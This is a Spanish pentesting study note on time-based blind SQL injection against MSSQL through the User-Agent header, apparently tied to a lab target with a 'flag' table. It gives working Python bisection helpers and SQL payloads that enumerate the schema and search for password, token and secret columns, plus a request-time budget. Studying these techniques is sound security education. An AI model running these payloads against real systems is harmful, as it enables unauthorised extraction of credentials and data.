---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Enumeracion
Descripción: "Enumerar el esquema completo a ciegas por tiempo: helpers reutilizables, el presupuesto de peticiones y cómo recortarlo con agregación"
Fecha de actualización: 2026-12-10
Nota previa: "[[07 - Diseño del oráculo temporal]]"
Nota siguiente: "[[09 - Exfiltración Out-of-Band por DNS]]"
Area: "[[SQLi Blind.base|SQLi Blind]]"
---
A diferencia del caso boolean (donde adivinamos la tabla `users` y la columna `password`), aquí no sabemos nada de la consulta salvo que usa el `User-Agent`. <mark style="background: #ADCCFFA6;">Hay que enumerar a ciegas la estructura completa —base, tablas, columnas— antes de saber qué volcar</mark>. La clave es construir dos helpers reutilizables sobre el [[07 - Diseño del oráculo temporal|oráculo]].

# Helpers: volcar números y cadenas

Encapsular la extracción [[05 - Optimización de la extracción|bit a bit]] en dos funciones genéricas hace el resto trivial:

```python
def dumpNumber(q, lo=0, hi=65535):
    """Biseca un número. Preferible al bit a bit: funciona con cualquier rango."""
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"({q}) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo

def dumpString(q, length, alfabeto=(32, 127)):
    """Biseca cada carácter dentro del alfabeto indicado."""
    out = []
    for i in range(1, length + 1):
        lo, hi = alfabeto
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(f"ASCII(SUBSTRING(({q}),{i},1)) > {mid}"):
                lo = mid + 1
            else:
                hi = mid
        out.append(chr(lo))
        print("".join(out), end="\r", flush=True)     # checkpoint visual
    return "".join(out)
```

<mark style="background: #FFB8EBA6;">Bisecar el número en lugar de extraerlo bit a bit es estrictamente mejor aquí</mark>: la versión bit a bit con `range(8)` se queda en 255 y falla silenciosamente con un `COUNT` mayor, mientras que la bisección sobre `[0, 65535]` cuesta 16 preguntas y no tiene ese techo. Y si sabes que el valor es pequeño, estrechar el rango lo abarata: `dumpNumber(q, 0, 64)` son 6 preguntas.

> [!important]+
> Con time-based, los [[05 - Optimización de la extracción|algoritmos optimizados]] no son un lujo: <mark style="background: #FFB86CA6;">7 peticiones por carácter a 5 s son 35 s por carácter; el bucle lineal de 95 valores serían más de 7 minutos **por carácter**</mark>. Bisección o SQL-anding son obligatorios.

# El presupuesto: calcula antes de lanzar

Esta es la diferencia entre un pentest profesional y uno que se queda a medias. Antes de escribir el bucle, haz la cuenta con `DELAY = 5 s` y un 50 % de respuestas verdaderas (una petición falsa es instantánea, así que el coste medio por pregunta es ~2,5 s + base):

| Dato | Preguntas | Tiempo estimado |
| - | - | - |
| `LEN(DB_NAME())` | 6 | ~15 s |
| `DB_NAME()` (8 car., alfabeto `a-z`) | 8 × 5 = 40 | ~2 min |
| `COUNT(*)` de tablas | 6 | ~15 s |
| 10 nombres de tabla (12 car. de media) | 10 × (5 + 12×5) = 650 | **~27 min** |
| 6 columnas de la tabla objetivo | ~400 | ~17 min |
| Un hash de 32 car. (alfabeto hex) | 6 + 32×4 = 134 | ~6 min |
| **Total de un volcado "mínimo"** | **~1.250** | **~52 min** |

<mark style="background: #8000E1A6;">Una hora, 1.250 peticiones al mismo endpoint, para un hash</mark>. Multiplícalo por una tabla de usuarios y entenderás por qué volcar a ciegas por tiempo no es una opción: se extrae lo justo para demostrar el impacto.

# Recortar el presupuesto: agregar antes de extraer

La optimización con más impacto no está en el algoritmo, está en **pedir menos cosas**. En lugar de enumerar tabla por tabla y columna por columna, construye **una sola cadena** con todo el esquema y extráela una vez:

```sql
-- MSSQL 2017+
(SELECT STRING_AGG(TABLE_NAME + '.' + COLUMN_NAME, ',')
   FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_CATALOG=DB_NAME())
-- MSSQL anterior a 2017
(SELECT TABLE_NAME + '.' + COLUMN_NAME + ','
   FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_CATALOG=DB_NAME() FOR XML PATH(''))
```

Te ahorras una bisección de longitud y un `OFFSET` por cada tabla y cada columna. Y como el alfabeto de un nombre de identificador es `a-z0-9_.,` (unos 40 símbolos), son **6 preguntas por carácter** en lugar de 7. Para 300 caracteres de esquema: 1.800 preguntas frente a las ~1.050 del enfoque iterativo… <mark style="background: #FF5582A6;">pero sin los ~16 `COUNT` y las ~16 longitudes intermedias, y con una sola bisección de longitud</mark>. El cálculo real depende del tamaño del esquema: con pocas tablas gana la agregación, con muchas conviene filtrar primero por nombre de columna sospechoso.

El filtro es, de hecho, la mejor optimización de todas: no enumeres el esquema, **busca** lo que quieres.

```sql
(SELECT STRING_AGG(TABLE_NAME + '.' + COLUMN_NAME, ',')
   FROM INFORMATION_SCHEMA.COLUMNS
  WHERE COLUMN_NAME LIKE '%pass%' OR COLUMN_NAME LIKE '%token%'
     OR COLUMN_NAME LIKE '%secret%' OR COLUMN_NAME LIKE '%key%')
```

# Enumerar el nombre de la base

```python
db_len  = dumpNumber("LEN(DB_NAME())", 0, 64)
db_name = dumpString("DB_NAME()", db_len, alfabeto=(45, 123))   # a-z0-9_-
```

# Enumerar tablas (con el matiz de MSSQL)

<mark style="background: #8000E1A6;">MSSQL no tiene `LIMIT`/`OFFSET` como MySQL</mark>: para recorrer resultados de uno en uno se usa la sintaxis estándar `ORDER BY ... OFFSET n ROWS FETCH NEXT 1 ROWS ONLY`:

```python
num_tables = dumpNumber(
    "SELECT COUNT(*) FROM information_schema.tables WHERE TABLE_CATALOG=DB_NAME()", 0, 256)

for i in range(num_tables):
    base = ("SELECT {} FROM information_schema.tables "
            f"WHERE TABLE_CATALOG=DB_NAME() ORDER BY table_name "
            f"OFFSET {i} ROWS FETCH NEXT 1 ROWS ONLY")
    tlen  = dumpNumber(base.format("LEN(table_name)"), 0, 128)
    tname = dumpString(base.format("table_name"), tlen)
    print(tname)        # -> 'flag', 'userAgents'
```

> [!warning]+
> El `ORDER BY table_name` es **obligatorio**, no estético: sin un orden determinista, el `OFFSET 3` de la petición que saca la longitud puede referirse a una tabla distinta que el `OFFSET 3` de la que saca los caracteres. El resultado son nombres mezclados que parecen un fallo del script.

# Enumerar columnas

Idéntico patrón sobre `information_schema.columns`, filtrando por la tabla de interés:

```python
num_cols = dumpNumber("SELECT COUNT(column_name) FROM INFORMATION_SCHEMA.columns "
                      "WHERE table_name='flag' AND TABLE_CATALOG=DB_NAME()", 0, 256)

for i in range(num_cols):
    base = ("SELECT {} FROM INFORMATION_SCHEMA.columns "
            f"WHERE table_name='flag' AND TABLE_CATALOG=DB_NAME() ORDER BY column_name "
            f"OFFSET {i} ROWS FETCH NEXT 1 ROWS ONLY")
    clen  = dumpNumber(base.format("LEN(column_name)"), 0, 128)
    print(dumpString(base.format("column_name"), clen))
```

# El flujo completo

<mark style="background: #FFB8EBA6;">La enumeración ciega replica la [[06 - Enumeración de la base de datos|enumeración non-blind]], pero cada dato cuesta peticiones y tiempo</mark>:

1. `DB_NAME()` → la base actual.
2. **Buscar** columnas sospechosas con `LIKE`, en vez de enumerar todo.
3. `SELECT <columna> ... OFFSET <fila>` → los datos, fila a fila.
4. Verificar el valor extraído con una única pregunta de igualdad.

> [!danger]+
> Volcar una tabla entera a ciegas por tiempo puede llevar **horas** y genera un volumen de peticiones enorme. <mark style="background: #FF5582A6;">En un objetivo real, extrae solo el dato que demuestra el impacto</mark>, guarda un *checkpoint* a disco tras cada carácter, y vigila el rate limiting: a este ritmo, un bloqueo a mitad obliga a empezar de nuevo. En producción, acuerda una ventana con el cliente: una hora de peticiones idénticas con `WAITFOR` es indistinguible de un ataque real y ocupa conexiones del *pool*.

Por eso, en la práctica, esta automatización a medida convive con [[SQLMap.base|SQLMap]] (`--technique=T --time-sec=5`), que gestiona reintentos, sesión y reanudación en su fichero de *session*. Y cuando ni el contenido ni el tiempo son canales viables, queda exfiltrar los datos por un canal externo: [[09 - Exfiltración Out-of-Band por DNS]].

> [!info]+ Fuentes
> - [Microsoft Learn — `FOR XML PATH`](https://learn.microsoft.com/en-us/sql/relational-databases/xml/use-path-mode-to-form-nested-xml) (agregación de filas antes de `STRING_AGG`)
> - [Microsoft Learn — `INFORMATION_SCHEMA.COLUMNS`](https://learn.microsoft.com/en-us/sql/relational-databases/system-information-schema-views/columns-transact-sql) (`TABLE_CATALOG` es la base de datos)
